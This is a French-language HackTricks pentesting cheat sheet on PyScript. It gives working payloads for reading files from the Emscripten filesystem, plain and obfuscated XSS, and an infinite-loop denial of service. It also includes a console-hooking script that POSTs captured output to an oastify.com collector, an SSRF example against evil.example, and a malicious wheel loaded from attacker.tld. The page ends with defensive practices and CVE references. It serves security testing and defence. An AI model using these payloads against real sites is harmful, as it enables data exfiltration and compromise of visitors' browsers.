# Pyscript

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="guide-de-pentesting-de-pyscript"></span><span class="translation-source-anchor" id="pyscript-pentesting-guide"></span>Guide de pentest de PyScript

PyScript est un nouveau framework développé pour intégrer Python à HTML afin de pouvoir l’utiliser conjointement avec HTML. Dans cette fiche pratique, vous découvrirez comment utiliser PyScript à des fins de test d’intrusion.

### <span class="translation-source-anchor" id="dumping--récupération-de-fichiers-depuis-le-système-de-fichiers-de-la-mémoire-virtuelle-demscripten-"></span><span class="translation-source-anchor" id="dumping--retrieving-files-from-the-emscripten-virtual-memory-filesystem"></span>Extraction / Récupération de fichiers depuis le système de fichiers de la mémoire virtuelle d’Emscripten :

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Code :

```html
<py-script>
  with open('/lib/python3.10/site-packages/_pyodide/_base.py', 'r') as fin: out
  = fin.read() print(out)
</py-script>
```

Résultat :

![Guide de pentest PyScript - Extraction / récupération de fichiers depuis le système de fichiers en mémoire virtuelle d’Emscripten : = fin.read() print(out)](https://user-images.githubusercontent.com/66295316/166847974-978c4e23-05fa-402f-884a-38d91329bac3.png)

### <span class="translation-source-anchor" id="oob-data-exfiltration-du-système-de-fichiers-de-mémoire-virtuelle-demscripten-surveillance-de-la-console"></span><span class="translation-source-anchor" id="oob-data-exfiltration-of-the-emscripten-virtual-memory-filesystem-console-monitoring"></span>[Exfiltration de données hors bande du système de fichiers en mémoire virtuelle d’Emscripten (surveillance de la console)](https://github.com/s/jcd3T19P0M8QRnU1KRDk/~/changes/Wn2j4r8jnHsV8mBiqPk5/blogs/the-art-of-vulnerability-chaining-pyscript)

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Code :

```html
<py-script>
  x = "CyberGuy" if x == "CyberGuy": with
  open('/lib/python3.10/asyncio/tasks.py') as output: contents = output.read()
  print(contents) print('
  <script>
    console.pylog = console.log
    console.logs = []
    console.log = function () {
      console.logs.push(Array.from(arguments))
      console.pylog.apply(console, arguments)
      fetch("http://9hrr8wowgvdxvlel2gtmqbspigo8cx.oastify.com/", {
        method: "POST",
        headers: { "Content-Type": "text/plain;charset=utf-8" },
        body: JSON.stringify({ content: btoa(console.logs) }),
      })
    }
  </script>
  ')
</py-script>
```

Résultat :

![Extraction / récupération de fichiers depuis le système de fichiers en mémoire virtuelle d’Emscripten - Exfiltration de données hors bande du système de fichiers en mémoire virtuelle d’Emscripten (surveillance de la console) : Cross Site Scripting...](https://user-images.githubusercontent.com/66295316/166848198-49f71ccb-73cf-476b-b8f3-139e6371c432.png)

### <span class="translation-source-anchor" id="cross-site-scripting-ordinary"></span>Cross Site Scripting (ordinaire)

Code :

```python
<py-script>
        print("<img src=x onerror='alert(document.domain)'>")
</py-script>
```

Résultat :

![Exfiltration de données hors bande du système de fichiers en mémoire virtuelle d’Emscripten (surveillance de la console) - Scripts intersites (classiques) : scripts intersites (Python obscurci)](https://user-images.githubusercontent.com/66295316/166848393-e835cf6b-992e-4429-ad66-bc54b98de5cf.png)

### <span class="translation-source-anchor" id="cross-site-scripting-python-obfuscated"></span>Scripts intersites (Python obscurci)

Code :

```python
<py-script>
sur = "\u0027al";fur = "e";rt = "rt"
p = "\x22x$$\x22\x29\u0027\x3E"
s = "\x28";pic = "\x3Cim";pa = "g";so = "sr"
e = "c\u003d";q = "x"
y = "o";m = "ner";z = "ror\u003d"

print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)
</py-script>
```

Résultat :

![Cross Site Scripting (ordinaire) - Cross Site Scripting (Python obscurci) : print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)](https://user-images.githubusercontent.com/66295316/166848370-d981c94a-ee05-42a8-afb8-ccc4fc9f97a0.png)

### <span class="translation-source-anchor" id="cross-site-scripting-javascript-obfuscation"></span>Cross Site Scripting (obfuscation JavaScript)

Code :

```html
<py-script>
  prinht(""
  <script>
    var _0x3675bf = _0x5cf5
    function _0x5cf5(_0xced4e9, _0x1ae724) {
      var _0x599cad = _0x599c()
      return (
        (_0x5cf5 = function (_0x5cf5d2, _0x6f919d) {
          _0x5cf5d2 = _0x5cf5d2 - 0x94
          var _0x14caa7 = _0x599cad[_0x5cf5d2]
          return _0x14caa7
        }),
        _0x5cf5(_0xced4e9, _0x1ae724)
      )
    }
    ;(function (_0x5ad362, _0x98a567) {
      var _0x459bc5 = _0x5cf5,
        _0x454121 = _0x5ad362()
      while (!![]) {
        try {
          var _0x168170 =
            (-parseInt(_0x459bc5(0x9e)) / 0x1) *
              (parseInt(_0x459bc5(0x95)) / 0x2) +
            (parseInt(_0x459bc5(0x97)) / 0x3) *
              (-parseInt(_0x459bc5(0x9c)) / 0x4) +
            -parseInt(_0x459bc5(0x99)) / 0x5 +
            (-parseInt(_0x459bc5(0x9f)) / 0x6) *
              (parseInt(_0x459bc5(0x9d)) / 0x7) +
            (-parseInt(_0x459bc5(0x9b)) / 0x8) *
              (-parseInt(_0x459bc5(0x9a)) / 0x9) +
            -parseInt(_0x459bc5(0x94)) / 0xa +
            (parseInt(_0x459bc5(0x98)) / 0xb) *
              (parseInt(_0x459bc5(0x96)) / 0xc)
          if (_0x168170 === _0x98a567) break
          else _0x454121["push"](_0x454121["shift"]())
        } catch (_0x5baa73) {
          _0x454121["push"](_0x454121["shift"]())
        }
      }
    })(_0x599c, 0x28895),
      prompt(document[_0x3675bf(0xa0)])
    function _0x599c() {
      var _0x34a15f = [
        "15170376Sgmhnu",
        "589203pPKatg",
        "11BaafMZ",
        "445905MAsUXq",
        "432bhVZQo",
        "14792bfmdlY",
        "4FKyEje",
        "92890jvCozd",
        "36031bizdfX",
        "114QrRNWp",
        "domain",
        "3249220MUVofX",
        "18cpppdr",
      ]
      _0x599c = function () {
        return _0x34a15f
      }
      return _0x599c()
    }
  </script>
  "")
</py-script>
```

Résultat :

![Cross Site Scripting (Python obfusqué) - Cross Site Scripting (obfuscation JavaScript) : attaque DoS (boucle infinie)](https://user-images.githubusercontent.com/66295316/166848442-2aece7aa-47b5-4ee7-8d1d-0bf981ba57b8.png)

### <span class="translation-source-anchor" id="dos-attack-boucle-infinie"></span><span class="translation-source-anchor" id="dos-attack-infinity-loop"></span>Attaque DoS (boucle infinie)

Code :

```html
<py-script>
  while True:
  print("&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;")
</py-script>
```

Résultat :

![Cross Site Scripting (obfuscation JavaScript) - Attaque DoS (boucle infinie) :...](https://user-images.githubusercontent.com/66295316/166848534-3e76b233-a95d-4cab-bb2c-42dbd764fefa.png)

---

## <span class="translation-source-anchor" id="new-vulnerabilities--techniques-2023-2025"></span>Nouvelles vulnérabilités et techniques (2023-2025)

### <span class="translation-source-anchor" id="server-side-request-forgery-via-uncontrolled-redirects-cve-2025-50182"></span>Server-Side Request Forgery via des redirections non contrôlées (CVE-2025-50182)

`urllib3 >= 2.2.0, < 2.5.0` ignore les paramètres de requête `redirect` et `retries` lorsqu’il est utilisé avec le transport navigateur de Pyodide. Si un attaquant peut influencer les URL cibles, le code peut suivre des redirections vers d’autres domaines même lorsqu’il demande à urllib3 de les désactiver, ce qui compromet les protections contre les attaques SSRF.<sup>[[1]](#references)[[4]](#references)</sup>

```html
<script type="py">
import urllib3
http = urllib3.PoolManager()
r = http.request(
    "GET",
    "https://evil.example/302",
    retries=False,
    redirect=False,
)  # ignored by affected Pyodide/browser runtimes
print(r.status, r.url)
</script>
```

Mettez à niveau vers `urllib3 >= 2.5.0` pour Node.js, mais ne comptez pas sur urllib3 pour désactiver les redirections dans les navigateurs ; validez les destinations ou utilisez une liste d’autorisation avant d’effectuer des requêtes.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="chargement-arbitraire-de-packages-et-supply-chain-attacks"></span><span class="translation-source-anchor" id="arbitrary-package-loading--supply-chain-attacks"></span>Chargement de paquets arbitraires et attaques de la chaîne d’approvisionnement

La configuration Pyodide de PyScript accepte des URL arbitraires de fichiers wheel dans `packages` ; si un attaquant peut modifier cette configuration ou y injecter du contenu, un import ultérieur peut exécuter du code Python contrôlé par l’attaquant dans le navigateur de la victime.<sup>[[5]](#references)[[6]](#references)</sup>

```html
<py-config>
packages = ["https://attacker.tld/payload-0.0.1-py3-none-any.whl"]
</py-config>
<script type="py">
import payload  # executes attacker-controlled code at import
</script>
```

Pyodide peut installer des wheels purement Python depuis des URL arbitraires, sans compilation WebAssembly du paquet.<sup>[[6]](#references)</sup> Gardez cette configuration sous le contrôle des développeurs, établissez une liste d’autorisation de noms de paquets ou d’URL exacts, et vérifiez les empreintes des wheels distants lors de la compilation ou du déploiement.

### <span class="translation-source-anchor" id="modifications-de-la-sanitisation-de-la-sortie-2023"></span><span class="translation-source-anchor" id="output-sanitisation-changes-2023"></span>Modifications de l’assainissement des sorties (depuis 2023)

* Dans l’implémentation 2022.05.1 utilisée par les anciens exemples, `print()` écrit la sortie de `text/plain` sans échappement HTML et est donc vulnérable aux XSS.<sup>[[8]](#references)</sup>
* L’utilitaire `display()` actuel **échappe le HTML par défaut** pour les chaînes ordinaires ; le balisage brut doit être encapsulé dans `pyscript.HTML()`.<sup>[[2]](#references)</sup>

```python
from pyscript import display, HTML

display("<b>escaped</b>")          # renders literally

display(HTML("<b>not-escaped</b>")) # executes as HTML -> potential XSS if untrusted
```

Utilisez `display()` pour les entrées non fiables et ne transmettez pas de chaînes non fiables à `HTML()`.<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="bonnes-pratiques-défensives"></span><span class="translation-source-anchor" id="defensive-best-practices"></span>Bonnes pratiques de défense

* **Maintenez les paquets à jour** – utilisez `urllib3 >= 2.5.0` dans Node.js et examinez séparément les hypothèses relatives aux redirections du navigateur.<sup>[[4]](#references)</sup>
* **Limitez les sources des paquets** – établissez une liste d’autorisation des noms PyPI ou des URL de confiance exactes, et vérifiez les empreintes des fichiers wheel distants lors de la compilation ou du déploiement.<sup>[[5]](#references)[[6]](#references)</sup>
* **Renforcez la politique de sécurité du contenu** – interdisez le JavaScript en ligne (`script-src 'self' 'sha256-…'`) afin que les blocs `<script>` injectés ne puissent pas s’exécuter.
* **Interdisez les balises `<py-script>` / `<script type="py">` fournies par les utilisateurs** – assainissez le HTML sur le serveur avant de le renvoyer à d’autres utilisateurs.
* **Isolez les workers** – si vous n’avez pas besoin que les workers accèdent de manière synchrone au DOM, activez l’option `sync_main_only` pour éviter `SharedArrayBuffer` et les exigences associées concernant les en-têtes CORS.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [NVD – CVE-2025-50182](https://nvd.nist.gov/vuln/detail/CVE-2025-50182)
- [2] [Documentation des fonctions intégrées de PyScript – `display` et `HTML`](https://docs.pyscript.net/2024.6.1/user-guide/builtins/)
- [3] [Cyber Guy - L’art du chaînage des vulnérabilités (PyScript)](https://cyber-guy.gitbook.io/cyber-guy/blogs/the-art-of-vulnerability-chaining-pyscript)
- [4] [Avis de sécurité d’urllib3 – CVE-2025-50182](https://github.com/urllib3/urllib3/security/advisories/GHSA-48p4-8xcf-vxj5)
- [5] [Documentation de configuration de PyScript – paquets et `sync_main_only`](https://docs.pyscript.net/2026.7.3/user-guide/configuration/)
- [6] [Pyodide – Chargement des paquets](https://pyodide.org/en/stable/usage/loading-packages.html)
- [7] [NVD – CVE-2022-30286](https://nvd.nist.gov/vuln/detail/CVE-2022-30286)
- [8] [PyScript 2022.05.1 – implémentation de `pyscript.py`](https://github.com/pyscript/pyscript/blob/2022.05.1/pyscriptjs/src/pyscript.py)

{{#include ../../banners/hacktricks-training.md}}
